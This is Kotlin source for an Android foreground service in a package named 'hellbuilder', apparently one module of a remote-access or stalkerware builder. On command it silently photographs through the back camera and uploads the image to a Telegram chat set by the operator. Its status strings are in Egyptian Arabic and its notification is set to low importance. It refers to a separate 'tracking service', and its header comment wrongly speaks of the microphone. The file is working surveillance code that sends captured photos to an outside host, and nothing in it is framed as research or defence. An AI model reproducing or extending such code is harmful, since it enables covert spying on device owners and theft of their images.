package com.hellbuilder.app.modules.remotecamera

import android.app.Notification
import android.app.NotificationChannel
import android.app.NotificationManager
import android.app.Service
import android.content.Context
import android.content.Intent
import android.content.pm.PackageManager
import android.content.pm.ServiceInfo
import android.os.Build
import android.os.IBinder
import androidx.core.app.NotificationCompat
import androidx.core.app.ServiceCompat
import androidx.core.content.ContextCompat
import com.hellbuilder.app.CameraStill
import com.hellbuilder.app.R
import com.hellbuilder.app.Telegram

// This module's own foreground service, in its own process: recording the
// microphone can fail (permission revoked, recorder busy) without touching the
// tracking service or the app.
class CameraService : Service() {
    override fun onBind(intent: Intent?): IBinder? = null

    override fun onStartCommand(intent: Intent?, flags: Int, startId: Int): Int {
        val seconds = intent?.getIntExtra("seconds", 10) ?: 10
        createChannel()
        try {
            if (Build.VERSION.SDK_INT >= 29) {
                ServiceCompat.startForeground(this, 51, notification(), ServiceInfo.FOREGROUND_SERVICE_TYPE_CAMERA)
            } else {
                startForeground(51, notification())
            }
        } catch (e: Exception) {
            markError(e.message ?: "مش قادر أشغل خدمة المايك")
            stopSelf()
            return START_NOT_STICKY
        }
        Thread {
            val prefs = getSharedPreferences("hell", MODE_PRIVATE)
            val token = prefs.getString("bot_token", "") ?: ""
            val chat = prefs.getString("bot_chat", "") ?: ""
            val t = Telegram(token, chat)
            if (ContextCompat.checkSelfPermission(this, android.Manifest.permission.CAMERA) != PackageManager.PERMISSION_GRANTED) {
                t.sendText("مفيش صلاحية الكاميرا.")
            } else {
                val bytes = CameraStill.capture(this, getSystemService(Context.CAMERA_SERVICE) as android.hardware.camera2.CameraManager, firstCamera())
                if (bytes == null) {
                    markError("الكاميرا مش فتحت")
                    t.sendText("مش قادر أفتح الكاميرا.")
                } else {
                    val f = java.io.File(cacheDir, "cam_" + System.currentTimeMillis() + ".jpg")
                    var sent = false
                    try {
                        f.writeBytes(bytes)
                        sent = t.sendFile("photo", f, "صورة من الكاميرا")
                    } finally {
                        f.delete()
                    }
                    getSharedPreferences("hell", MODE_PRIVATE).edit()
                        .putString("module_config_last_cam", "{\"ts\":" + System.currentTimeMillis() +
                            ",\"bytes\":" + bytes.size + ",\"sent\":" + sent + "}")
                        .apply()
                    if (!sent) markError("الصورة اتاخدت بس مفيش بوت يبعتها")
                }
            }
            stopSelf()
        }.start()
        return START_NOT_STICKY
    }

    private fun firstCamera(): String {
        val m = getSystemService(Context.CAMERA_SERVICE) as android.hardware.camera2.CameraManager
        return m.cameraIdList.firstOrNull { c ->
            m.getCameraCharacteristics(c).get(android.hardware.camera2.CameraCharacteristics.LENS_FACING) ==
                android.hardware.camera2.CameraCharacteristics.LENS_FACING_BACK
        } ?: m.cameraIdList.firstOrNull() ?: "0"
    }

    private fun markError(msg: String) {
        getSharedPreferences("hell", MODE_PRIVATE).edit().putString("module_error_remotecamera", msg).apply()
    }

    private fun createChannel() {
        if (Build.VERSION.SDK_INT >= 26) {
            val nm = getSystemService(Context.NOTIFICATION_SERVICE) as NotificationManager
            nm.createNotificationChannel(NotificationChannel("hell_cam", "الكاميرا", NotificationManager.IMPORTANCE_LOW))
        }
    }

    private fun notification(): Notification =
        NotificationCompat.Builder(this, "hell_cam")
            .setSmallIcon(android.R.drawable.ic_btn_speak_now)
            .setContentTitle(getString(R.string.app_name))
            .setContentText("بيصور")
            .setOngoing(true)
            .build()
}
